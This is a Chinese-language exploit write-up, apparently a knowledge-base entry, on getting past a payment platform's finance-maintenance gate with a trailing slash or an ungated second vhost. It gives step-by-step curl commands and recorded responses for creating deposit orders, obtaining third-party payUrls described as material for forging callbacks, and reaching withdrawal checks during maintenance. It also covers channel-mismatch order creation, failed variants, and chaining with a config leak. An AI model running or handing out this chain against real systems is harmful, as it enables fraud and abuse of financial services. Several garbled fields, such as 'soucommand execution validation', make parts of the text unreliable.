# tg-game-api 财务维护门 FINANCE_MAINTENANCE 绕过（尾斜杠变体 + app vhost 无门）

## 影响与价值
财务维护中间件按「不带尾斜杠的精确路径」判定拦截：canonical 路径在维护期返回
503 {"error":{"code":"FINANCE_MAINTENANCE"}}，加一个尾斜杠即整门失效；
同一后端的另一个 vhost（app 前端代理面 /api/*）根本没挂这个门。
结果：维护期仍可 ① 创建平台内充值订单 ② 走三方渠道下单接口拿到真实
orderNo + payUrl（可作为后续回调伪造的素材）③ 提现请求穿透到业务层
（只差提现密码等业务前置，不再被 503 挡住）。

维护门路径匹配缺口已在三个端点确认：/api/wallet/deposit/、/api/wallet/withdraw/、
/api/withdraw/requests/（读面 GET 与写面 POST 均穿透）。这是「逐条路由精确字符串比较」
而非挂载级 use() 守卫的典型症状。

## 前置条件
1. 自有账号 JWT（点击注册即可获得；register 接口幂等可重拿，login 时账号名小写化）：
   POST /api/auth/register  {"username":"<REDACTED>","password":"<REDACTED>","confirmPassword":"<REDACTED>"}
   然后 POST /api/auth/login 换 token（payload 含 userId / authVersion）。
2. curl --noproxy '*' 直连（走系统代理/平台出口会污染响应甚至 403）。
3. 平台处于财务维护期（判据：canonical 充值路由返回 503 FINANCE_MAINTENANCE；
   若 canonical 也 200，说明维护门未启用，无对照价值）。
4. 打提现写面还需：POST /api/user/security/withdraw-password/set 设提现密码，
   再 POST /api/wallet/withdraw-addresses 建至少一个提现地址（否则停在
   WITHDRAW_PASSWORD_NOT_SET / 无地址，看不到更深的业务码）。

下文 <API> = 挂维护门的 API 域名，<APP> = 同后端的前端域名（其 /api 代理面无门）。

## 复现链（七步，同一 token、串行间隔 ≥2s）

### 1) 登录取 token
POST /api/auth/login HTTP/1.1
Host: <API>
Content-Type: application/json

{"username":"<REDACTED>","password":"<REDACTED>"}
→ 200 {"success":true,"data":{"token":"eyJ..."}}    # 记为 $T

### 2) 基线对照：维护门确实生效（canonical，无斜杠）
$ curl -s --noproxy '*' -X POST -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
    -d '{"amount":10}' https://<API>/api/wallet/deposit
{"success":false,"error":{"code":"FINANCE_MAINTENANCE","message":"充值与提款系统维护中，请稍后再试。"}}  [503]

### 3) 绕过 1：仅加尾斜杠 → 创建真实充值订单（注意：改参数/换目标，不要重写脚本）
$ curl -s --noproxy '*' -X POST -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
    -d '{"amount":10}' https://<API>/api/wallet/deposit/
{"success":true,"data":{"id":"1821","orderNo":"DMW8UJ9W9BF1561","userId":"<uid>","amount":"10.00","channel":"usdt_trcontrol channel0","...,"status":"pending","autoCredited":false,...}}  [200]
# 同 body multipart/form-data（amount / channel=usdt:1 / channelId=1）同样成立：
#   POST /api/wallet/deposit/  → 201 {"id":"1836","orderNo":"DMW8UPN4HCC0727",...,"status":"pending"}
#   复现 4 次：id 1836/1840/1841/1842，orderNo DMW8UPN4HCC0727 / DMW8USNWW3A3279 / DMW8USQP21029C3 / DMW8USTI7AB5E4D

### 4) 绕过 2：同后端 app vhost 根本无门（无需任何变体）
$ curl -s --noproxy '*' -X POST -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
    -d '{"amount":10}' https://<APP>/api/wallet/deposit
{"success":true,"data":{"id":"1825","orderNo":"DMW8UK7OR8B24BA",...}}  [200]

### 5) 提现侧同样绕过：穿透到业务层（不再 503，差业务前置）
$ curl -s --noproxy '*' -X POST -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
    -d '{"amount":10}' https://<API>/api/withdraw/requests/
{"success":false,"error":{"code":"WITHDRAW_PASSWORD_NOT_SET","message":"请先设置提现密码"}}  [400]
# 另一形态：POST /api/wallet/withdraw/ {"amount":10} → 400 VALIDATION_ERROR/Required（亦已穿透）
# canonical 对照（无斜杠）：503 FINANCE_MAINTENANCE

### 6) 三方渠道下单同样绕过（返回可继续伪造回调的真实 orderNo + payUrl）
$ curl -s --noproxy '*' -X POST -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
    -d '{"amount":10}' https://<API>/api/deposits/okpay/create/
{"success":true,"orderNo":"DMW8UK058B35F2F","payUrl":"https://t.me/OkayPayBot?start=shop_deposit--<32hex>"}  [200]
# /api/deposits/kkpay/create/ → orderNo DMW8UK2F08DCEF7 + payUrl t.me/kkpay?start=merchant_deposit--<32hex>
# /api/deposits/dali/create/  → orderNo DMW8UK4RR509132 + payUrl t.me/dlqb?start=merchant_deposit--<32hex>

### 7) 端点三 /api/withdraw/requests/：读+写双面穿透（finding 1268，2026-11-10 05:55–06:05Z 实测）
同一账号、同一分钟、同一 body，仅路径不同（排除「维护期已结束」的时间因素）：
- POST /api/withdraw/requests  {"amount":10,"payoutMethod":"usdt_trcontrol channel0","withdrawAddressId":541,"withdrawPassword":"<pw>"}
  → 503 / 86B  {"success":false,"error":{"code":"FINANCE_MAINTENANCE",...}}
- POST /api/withdraw/requests/ 同 body
  → 400 / 88B  {"success":false,"error":{"code":"ADDRESS_COOLDOWN","message":"新绑定的提现地址需等待 24 分钟后才能使用"}}

读面（同一门，GET 也穿透，回完整分页结构）：
- GET /api/withdraw/requests   → 503 / 86B FINANCE_MAINTENANCE
- GET /api/withdraw/requests/  → 200 / 68B
  {"success":true,"data":{"items":[],"total":0,"limit":20,"offset":0}}

写面三层业务链 oracle（同一尾斜杠端点，仅改变量；用于证明门后逻辑真的执行到哪一层）：
| 变量组合 | 回显 | 判读 |
|---|---|---|
| 自有地址 id + 正确提现密码 | 400 / 88B ADDRESS_COOLDOWN | 已查到地址记录、已过提现密码校验 |
| 他人地址 id | 400 / 86B WITHDRAW_ADDRESS_NOT_FOUND | 已进入地址归属过滤 |
| 自有地址 + 错误提现密码 | 400 / 81B INVALID_WITHDRAW_PASSWORD「提现密码错误」 | 密码层真比对 |
| 自有地址 + 缺提现密码 | 400 / 73B VALIDATION_ERROR「请输入提现密码」 | DTO 校验层 |
| 自由文本 address / payoutAccountNo / withdrawAddress | 400 / 73B「请选择提现地址」 | 只认地址簿 id，不接受任意文本 |

形态矩阵（本端点，说明是「精确路径挂载」而非全局中间件）：
- POST //api/withdraw/requests      → 503 / 86B 同形
- POST /api/withdraw/REQUESTS       → 503 / 86B 同形
- POST /api/withdraw/requests?x=1   → 503 / 86B 同形
- POST /api/withdraw/requests/      → 400 业务码（唯一放行形态）

影响与边界：维护期关闸对该路由形同虚设，任意持有效账号者可在维护期走完提现申请全流程前置校验；
实测两个自有账号 balanceCents=0、frozenBalanceCents=0、version=0、ledger items=[] 全程零变化，
未产生任何提现单、零资金动作。故本条证明「维护门失效 + 完整业务前置校验可达」，不是实际资金下发。

## 通道错配（补充，2026-11-09 06:00–06:04Z 实测）
上游匿名信息泄露 GET /api/payment/deposit-config（200，约 4165B）给出 channelId 映射：
usdt=1 / okpay=2 / kkpay=4 / dali=5 / aba=6（含 manualReview 标记）。
渠道下单接口不对 channelId 做跨通道归属校验：
- POST /api/deposits/kkpay/create  {"amount":10,"channelId":1} → 200 orderNo=DMW8UP886CE4F08,
  payUrl=https://t.me/kkpay?start=merchant_deposit--<32hex>
- POST /api/deposits/dali/create   {"amount":10,"channelId":6} → 200 orderNo=DMW8UPBCCB3CF1A
⇒ 任意通道号可在任意渠道路由建单，可作订单/回调伪造实验的载荷通道；但订单仍为 pending，无自动入账。

## 判据（何时算命中）
- 同一 token、同一 body，秒级间隔：canonical → 503 FINANCE_MAINTENANCE；带尾斜杠 → 200 建单 / 400 业务错误 = 命中；
- 提现侧判据：加斜杠后错误码从 FINANCE_MAINTENANCE 变成 WITHDRAW_PASSWORD_NOT_SET /
  ADDRESS_COOLDOWN / WITHDRAW_ADDRESS_NOT_FOUND / INVALID_WITHDRAW_PASSWORD 等业务码，
  说明门后逻辑已被执行（错误码越深，穿透层数越深）；
- 读面判据：GET 加斜杠由 503 变 200 且返回 items/total/limit/offset = 读面穿透；
- app vhost 同路径无斜杠直接 200 / 业务错误 = 第二命中路径。

## 影响边界（必须诚实标注）
追加 status=credited / autoCredited=true / soucommand execution validation=onchain_auto / reviewerId=1 / amountSoucommand execution validation=onchain
（multipart 与 JSON 各一次，id 1843/1844）→ 响应恒为 status:pending / autoCredited:false / txHash:null，
服务端按白名单取字段，无字段级赋值；txHash / tx_hash 均被丢弃。
链上自动入账只能由真实链上 USDT 转账触发地址池监控（/api/wallet/deposit-address 的
address.lastSyncedAt 实时刷新），该最后一环未执行（涉真实资金）。
⇒ 本条实证影响 = 维护门绕过 + 订单写入 + 通道错配建单 + 提现业务链可达，**不等于伪造入金闭环**。

## 已证伪的变体（同一门，均仍 503 —— 不是门整体失效，是路由匹配缺陷）
PUT/PATCH/OPTIONS 方法切换、?channelId=6、body channelId=6+channel=okpay、
//api/wallet/deposit、/api/wallet/./deposit、/api/WALLET/DEPOSIT、
/api/wallet/%64eposit、/api/wallet/deposit%2f → 全部仍 503 FINANCE_MAINTENANCE / 404；
/api/wallet/deposit%00 → nginx 400 Bad Request。
/api/withdraw/requests 侧同样：//api/withdraw/requests、/api/withdraw/REQUESTS、?x=1 全 503，
只有「尾斜杠」与「app vhost」两条路走得通，不要在其它编码/大小写/方法变体上浪费时间。

## 失败时的常见原因
- 响应像代理页/403：没加 --noproxy '*'，或 Host/vhost 不对；
- canonical 也返回 200：平台不在财务维护期，无对照基准，本缺陷无从体现；
- 401：token 过期或账号未注册成功（register 幂等，重打即可；login 账号名会被小写化）；
- TOKEN_REVOKED：同账号重复登录使 authVersion 递增顶掉旧 JWT，先 login 换票再串行使用；
- 提现写面只回 WITHDRAW_PASSWORD_NOT_SET：账号未设提现密码/未建地址，先按前置条件 4 补齐；
- 响应异常/429：请求过快，串行间隔 ≥2s。

## 关联条目
- 同平台零凭据通道泄露：/api/payment/deposit-config 非预期读取（kb#645），
  可与本条组合：先拿全部充值通道/收款地址，再在维护期用本条路子建单下单。
- 通道级维护门 DEPOSIT_UNAVAILABLE 失效 + channel 字段零白名单：kb#751（同任务 finding 740）。
- Express 类维护门通用打法矩阵：kb#649（判据 + 变体矩阵 + "绕过≠入金"边界）。